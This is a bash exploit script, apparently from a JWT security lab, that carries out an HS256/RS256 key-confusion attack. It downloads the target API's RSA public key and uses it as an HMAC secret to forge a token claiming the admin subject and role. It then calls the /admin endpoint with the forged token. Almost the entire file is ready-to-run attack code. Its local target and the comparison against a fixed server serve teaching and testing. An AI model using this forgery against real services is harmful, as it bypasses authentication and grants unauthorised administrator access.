#!/usr/bin/env bash
# Attack #2 — HS256 / RS256 key confusion
#
# The vulnerable API issues RS256 tokens and publishes its RSA public key at
# /jwks.pem. Its verifier picks the algorithm from the token header, so an
# attacker who signs an HS256 token using the PUBLIC KEY bytes as the HMAC
# secret bypasses authentication: the server HMACs with the same bytes and
# gets a match.
#
# Target: vulnerable-api (default :4000). Should fail against :4001.
set -euo pipefail
BASE="${BASE:-http://localhost:4000}"

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

PUBKEY_PEM=$(curl -sS "${BASE}/jwks.pem")
echo "[+] Fetched RSA public key from ${BASE}/jwks.pem"

# Header: HS256 + kid=rsa-pub so the vulnerable verifier loads the RSA pubkey
# from its key store and uses those bytes as the HMAC secret.
HEADER=$(printf '{"alg":"HS256","typ":"JWT","kid":"rsa-pub"}' | b64url)
NOW=$(date +%s)
EXP=$((NOW + 3600))
PAYLOAD=$(printf '{"sub":"admin","role":"admin","iat":%s,"exp":%s,"iss":"jwtseclab-vuln","aud":"jwtseclab-clients"}' "$NOW" "$EXP" | b64url)

SIGNING_INPUT="${HEADER}.${PAYLOAD}"
SIG=$(printf '%s' "$SIGNING_INPUT" \
  | openssl dgst -sha256 -mac HMAC -macopt "key:${PUBKEY_PEM}" -binary \
  | b64url)

TOKEN="${SIGNING_INPUT}.${SIG}"
echo "[+] Forged HS256-signed-with-RSA-pubkey token:"
echo "$TOKEN"
echo
echo "[+] Calling /admin:"
curl -sS -H "Authorization: Bearer ${TOKEN}" "${BASE}/admin"
echo
